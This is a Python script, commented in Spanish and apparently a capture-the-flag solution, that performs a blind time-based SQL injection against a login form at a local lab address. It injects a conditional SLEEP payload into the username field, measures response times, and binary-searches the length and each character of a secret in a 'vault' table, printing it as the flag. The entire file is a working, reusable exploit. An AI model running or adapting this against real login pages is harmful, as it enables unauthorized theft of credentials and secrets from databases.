#!/usr/bin/env python3
"""Extracción del token de la bóveda mediante SQL injection time-based a ciegas."""
import sys
import time

import requests

BASE = "http://172.17.0.2"
URL = f"{BASE}/login.php"
DELAY = 0.25
THRESHOLD = 0.12
LABEL_HEX = b"master_recovery_token".hex()
TARGET = f"(SELECT secret FROM vault WHERE label=0x{LABEL_HEX})"

session = requests.Session()
queries = 0


def delay_condition(condition: str) -> float:
    """Devuelve el tiempo de respuesta de: admin' AND IF(condition,SLEEP(DELAY),0) -- -"""
    global queries
    t0 = time.perf_counter()
    session.post(
        URL,
        data={"username": f"admin' AND IF({condition},SLEEP({DELAY}),0) -- -", "password": "x"},
        allow_redirects=False,
        timeout=5,
    )
    queries += 1
    return time.perf_counter() - t0


def is_true(condition: str) -> bool:
    return delay_condition(condition) > THRESHOLD


def extract_length() -> int:
    lo, hi = 1, 80
    while lo < hi:
        mid = (lo + hi) // 2
        if is_true(f"LENGTH({TARGET})>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo


def extract_char(pos: int) -> str:
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi) // 2
        cond = f"ASCII(SUBSTRING({TARGET},{pos},1))>{mid}"
        if is_true(cond):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main() -> int:
    start = time.perf_counter()
    print("[*] Blind time-based SQLi -> vault.secret (id=2)")
    t_false = delay_condition("1=0")
    t_true = delay_condition("1=1")
    print(f"[.] Condición FALSA      : {t_false:.3f}s")
    print(f"[.] Condición VERDADERA  : {t_true:.3f}s (SLEEP {DELAY}s)")

    length = extract_length()
    print(f"[+] Longitud del secreto : {length}")

    if sys.stderr.isatty():
        sys.stderr.write(f"[.] Extrayendo           : 0/{length} caracteres")
        sys.stderr.flush()
    secret = ""
    for pos in range(1, length + 1):
        secret += extract_char(pos)
        if sys.stderr.isatty():
            sys.stderr.write(f"\r[.] Extrayendo           : {pos}/{length} caracteres")
            sys.stderr.flush()
    if sys.stderr.isatty():
        sys.stderr.write("\r\033[K")
        sys.stderr.flush()
    print(f"[.] Extraído             : {length}/{length} caracteres")

    flag = secret
    print(f"[+] Flag                 : {flag}")
    print(f"[+] Consultas            : {queries} | Tiempo total: {time.perf_counter() - start:.1f}s")
    return 0


if __name__ == "__main__":
    sys.exit(main())
